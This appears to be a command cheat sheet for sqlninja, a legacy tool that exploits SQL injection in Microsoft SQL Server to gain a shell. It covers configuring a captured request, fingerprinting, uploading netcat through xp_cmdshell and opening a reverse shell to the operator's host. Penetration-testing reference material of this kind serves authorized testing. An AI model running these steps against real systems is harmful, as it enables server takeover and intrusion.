# Introduction

+ sqlninja is a Perl tool focused on exploiting SQL injection in Microsoft SQL Server backends.
+ Its goal isn't data dumping — it focuses on getting a shell: uploading binaries, spawning netcat reverse shells, adding DB users, and privilege escalation via `xp_cmdshell`.
+ It pairs with a hand-crafted HTTP request (usually captured with Burp or Qualys) stored in a config file.
+ Legacy tool — still useful against old MS SQL / IIS estates, but unmaintained compared to sqlmap.

# Commands

1. **Create a config file for the target:**
```bash
$ cp sqlninja.conf.example sqlninja.conf && nano sqlninja.conf
```
+ Set `httprequestfile` (a saved raw request containing your injected request), the SQLi marker, and callback host/port for reverse shells.

2. **Run sqlninja with that config:**
```bash
$ sqlninja -m script.conf
```
+ Or run with the default `sqlninja.conf` in the working directory.

3. **Fingerprint the backend first:**
```bash
$ sqlninja -m script.conf -f
```
+ Confirms MS SQL version and whether `xp_cmdshell` is enabled.

4. **Wordlist / brute mode on parameter (older usage):**
```bash
$ sqlninja -m script.conf -w wordlist.txt
```

5. **Upload netcat and get a reverse shell:**
```bash
$ sqlninja -m script.conf -t 1
```
+ Steps through modules: ftp upload of `nc.exe`, then reverse-connect back to your host.

## Options

+ `-m <script>` — use a named module/script configuration instead of the default `sqlninja.conf`.
+ `-f` — fingerprint mode (identify DB version and capabilities).
+ `-t <n>` — pick a technique step (e.g. 1 = upload netcat, 2 = reverse shell).
+ `-w <file>` — use a wordlist during data extraction.

## Notes

+ Capture the vulnerable request from Burp/ZAP and save the raw HTTP text — sqlninja replays that exact request.
+ Requires a Windows target with MS SQL (2000/2005 era behaves best) and ideally an outbound path for reverse shells.
+ Consider sqlmap for general SQLi and only reach for sqlninja when you need shell-on-MSSQL mechanics.
+ Kali: `apt install sqlninja`.
+ Arch: mostly unavailable in official repos — grab the source from GitHub (wares/sqlninja mirror) and run `perl sqlninja`; used only for legacy work.
